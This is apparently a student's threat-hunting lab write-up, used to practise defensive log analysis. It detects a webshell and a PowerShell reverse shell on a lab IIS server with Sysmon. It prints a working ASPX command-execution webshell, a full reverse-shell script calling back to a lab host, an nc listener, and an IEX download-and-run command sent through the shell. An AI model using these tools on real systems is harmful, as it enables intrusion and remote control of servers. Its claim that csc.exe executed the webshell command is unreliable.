## Lab Overview

In this hands-on lab, you will step into the role of a Threat Hunter tasked with detecting and analyzing malicious activity using Sysmon logs. The scenario centers around a compromised web server where an attacker uploads a WebShell and then leverages it to establish a PowerShell reverse shell. You will reconfigure Sysmon to improve visibility into process execution, file creation, and network connections, then correlate events to uncover attacker behaviors.
This lab mimics real-world intrusion tactics and shows how defenders can use endpoint telemetry to identify signs of web exploitation, lateral movement preparation, and persistence mechanisms.


## Task 1 - Reconfiguring Sysmon to Monitor Process Execution + File Execu

Made the following change to my sysmonconfig: 

![{5BAD4EC2-04FA-4C6B-8654-4622FF1C237A}](https://github.com/user-attachments/assets/48d913e7-8aba-4934-8152-ef28759ef875)

## Task 2 - Detecting WebShell Activity Using Sysmon

**Step 1:**

Ran the following nmap scan to check for open services and ports: 

```
nmap -p- -sC -sV -Pn -vvv 192.168.56.22 -oA SRV02_Report
```

**Step 2**

Then we found that SRV02 was running an IIS server on port 80 which has a basica file upload center: 

![{45F86824-9938-49A4-866A-5AD4D8CDE542}](https://github.com/user-attachments/assets/71a69990-414e-42dc-95d0-600058d331fd)

**Step 3:** 

We then uploaded a webshell to this service in the webshell was the following: 

```
<%@ Page Language="C#" Debug="false" Trace="false" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>

<script runat="server">
protected void Page_Load(object sender, EventArgs e)
{
    // Get the command from the URL query string (?cmd=whoami)
    string cmd = Request.QueryString["cmd"];

    // If command is not empty, execute it and return output
    if (!string.IsNullOrEmpty(cmd))
    {
        string output = ExecuteCmd(cmd);
        OutputResult(output);
   }
}

protected string ExecuteCmd(string arg)
{
    // Configure how the process (cmd.exe) will run
    ProcessStartInfo psi = new ProcessStartInfo();
    psi.FileName = "cmd.exe";             // Use Windows command shell
    psi.Arguments = "/c " + arg;          // /c means "run the command then exit"
    psi.RedirectStandardOutput = true;    // Capture the command output
    psi.UseShellExecute = false;          // Needed to redirect output

    // Start the process and capture the output
    using (Process p = Process.Start(psi))
    using (StreamReader stmrdr = p.StandardOutput)
    {
        string result = stmrdr.ReadToEnd();
        return result;
    }
}

protected void OutputResult(string result)
{
    // Send the output back to the browser in a readable format
    Response.Write("<pre>");
    Response.Write(Server.HtmlEncode(result)); // Encode to prevent HTML injection
    Response.Write("</pre>");
}
</script>
```

![{41E9DD2D-07DD-4E53-BCEB-01BF6ECBF6D0}](https://github.com/user-attachments/assets/b52914f2-3524-40f0-ab57-19780b8c6591)

**Step 4:**

We then ran a command through this webshell by running the following: 

```
http://192.168.56.22/upload/shell.aspx?cmd=whoami
```

Deliverable #2.1 - What user context was the web server running in? Provide a screenshot of the result with your explanation: 

![{21C910A9-F69E-498A-AEC9-892200235B0E}](https://github.com/user-attachments/assets/040af9b4-fb24-481f-a1e0-5e717ed2ec0d)

The user is running under the identity of the application pool. 

“An application pool identity allows you ro run an application pool under a unique account without having to create and manage domain or local accounts” -  https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities

**Step 5:** 

We want to create a directory called ‘tools’ which we usually would do by running the following: 

```
http://192.168.56.22/upload/shell.aspx?cmd=mkdir tools
```

But we did not have necessary permission in that file location to create a directory. So instead we sent it somewhere else where we did have permission: 

```
http://192.168.56.22/upload/shell.aspx?cmd=mkdir C:\Windows\Temp\tools
```

Then to check to make sure it went there: 

Deliverable #2.2 – Run the ‘dir’ command after creating the directory named tools to show proof that the execution was successful: 

```
http://192.168.56.22/upload/shell.aspx?cmd=dir C:\Windows\Temp\
```

![{68579995-BB66-4607-B833-400E0236AD7D}](https://github.com/user-attachments/assets/9258719c-3154-47ee-ad1f-139ff4dec626)

**Step 6:**

Let’s check our Sysmon results to make sure that we can hunt the threat actor’s activity and answer the questions below.

Deliverable #2.3 – Related to the webshell uploaded. What was the full path and name of the file created (Event ID 11): 

Path: C:\inetpub\wwwroot\upload

Name: shell.aspx

![{ADF2C1C5-2C9D-4D56-A4D7-4EB5A8566BF0}](https://github.com/user-attachments/assets/9d42d458-cbad-4a3b-8768-a6c79694c821)

Deliverable #2.4 – What process executed the command (Event ID 1)? Was it a known IIS process: 


The process was csc.exe. 

Yes it is a known IIS process. Csc.exe is the Visual C# Command-Line Compiler and is a tool included with the .NET Framework. It can be used by IIS when developing and deploying web applications. 

![{8570AED3-573A-4C94-BCBF-2A077E863EEF}](https://github.com/user-attachments/assets/10746002-b904-4a6c-a350-2159aedb94b0)

Deliverable #2.5 – Which user was associated with the file creation and process execution?

Process Execution user: 

![{A5888B62-3B1C-4A7B-B263-BB9FA3DA68C5}](https://github.com/user-attachments/assets/3c04ec01-273b-408a-a7be-ac05b6822870)

File Creation user: 

![{8ED1C011-B83E-4B73-8581-35F9610EAEEA}](https://github.com/user-attachments/assets/4e678163-ad47-4aac-a267-b35cf72accb1)

## Task 3 — Detecting PowerShell Backdoor Using Sysmon

**Step 1**: Reconfigure sysmon for detection

Modified my process creation and network connection ID’s to include the following: 

![{573B15CB-204E-4A8C-877E-33DA815A9387}](https://github.com/user-attachments/assets/7ad26e67-5a23-4bdd-bb7d-029fba295868)

Thenreapply

```
Sysmon64.exe -c sysmonconfig.xml
```

**Step 2:**

Download the ‘revshell.ps1’ provided to us. Include the following: 

```
# Create a TCP client to connect to the attacker's server
$server = New-Object System.Net.Sockets.TcpClient('192.168.56.50', 8080)
if ($server -eq $null) { exit 1 }

# Get the network stream for communication
$stream = $server.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$buffer = New-Object Byte[] 1024
$encoding = New-Object System.Text.AsciiEncoding

do {
    # Send the "PS> " prompt
    $writer.Write($([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('UABTAD4AIAA='))))  # "PS> "
    $writer.Flush()

    # Wait for a command from the server
    $read = $null
    while ($stream.DataAvailable -or ($read = $stream.Read($buffer, 0, 1024)) -eq $null) { }

    # Decode and execute the command
    $data = $encoding.GetString($buffer, 0, $read)
    $output = iex $data 2>&1 | Out-String

    # Prepare response with current working directory
    $prompt = $output + (Get-Location).Path + '> '
    $sendBytes = $encoding.GetBytes($prompt)

    # Send response back to server
    $writer.Write($sendBytes, 0, $sendBytes.Length)
    $writer.Flush()
}
while ($data -ne $([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('ZQB4AGkAdAA='))))  # "exit"

# Close the stream and TCP connection
$writer.Close()
$server.Close()

```

**Step 3:** 

Start the listener on attacking machine 

```
nc -lvnp 8080 
```

**Step 4:** 

Retrieve our reverse shell - Using shell.aspx, retrieve revshell.ps1 by running the following command through our webshell: 

```
http://192.168.56.22/upload/shell.aspx?cmd=powershell.exe%20-exec%20Bypass%20-noexit%20-C%20%22IEX%20(New-Object%20Net.WebClient).DownloadString(%27http://192.168.56.50/revshell.ps1%27)%22
```

**Step 5:**

Then you should be connected on victim machine: 

![{03547DD6-7CAA-4D97-994A-01BBD3470175}](https://github.com/user-attachments/assets/44a64c2f-e50b-4421-ab94-6f12a8e42073)


**Step 6:**

Run some commands: 

![{16E438C6-6091-48ED-9760-B941D18F761D}](https://github.com/user-attachments/assets/9ec88741-4f5c-45e7-a634-1395e725321a)

![{AF230002-D401-4192-8176-88B4E8CFE252}](https://github.com/user-attachments/assets/d8741fa1-d2da-4203-87ce-4221835335fd)


**Step 7:**

Search sysmon logs and analyze to find out what happened and answer the following: 

Deliverable #3.1: Which user initiated the PowerShell script?

IIS APPPOOL\DefaultAppPool:

![{6211E434-3F99-4FE7-AB6C-30761F6853B7}](https://github.com/user-attachments/assets/97b5e46e-45db-4b17-b884-53465edd8c83)

Deliverable #3.2: Which process opened the network connection to port 8080?

![{7FFB0093-D3E2-4208-B594-0A602036311F}](https://github.com/user-attachments/assets/ce9c115c-5a57-4015-b44f-de76f85b5798)

Deliverable #3.3: Can you find the exact commands executed remotely (e.g., ipconfig)?

![{FD91BAD7-E3D7-4C95-9F32-C5B1C5A053DF}](https://github.com/user-attachments/assets/d7c8fc9d-88c1-4bd6-868d-394992a5c310)

It is not like it usually is where you can actually read the command line because it just shows the parent command line as the reverse shell:

![{1817028F-4A40-4542-9D85-4CFE2C286BD6}](https://github.com/user-attachments/assets/4ae4620d-4f27-4af3-9dad-1f0ae8b0e836)



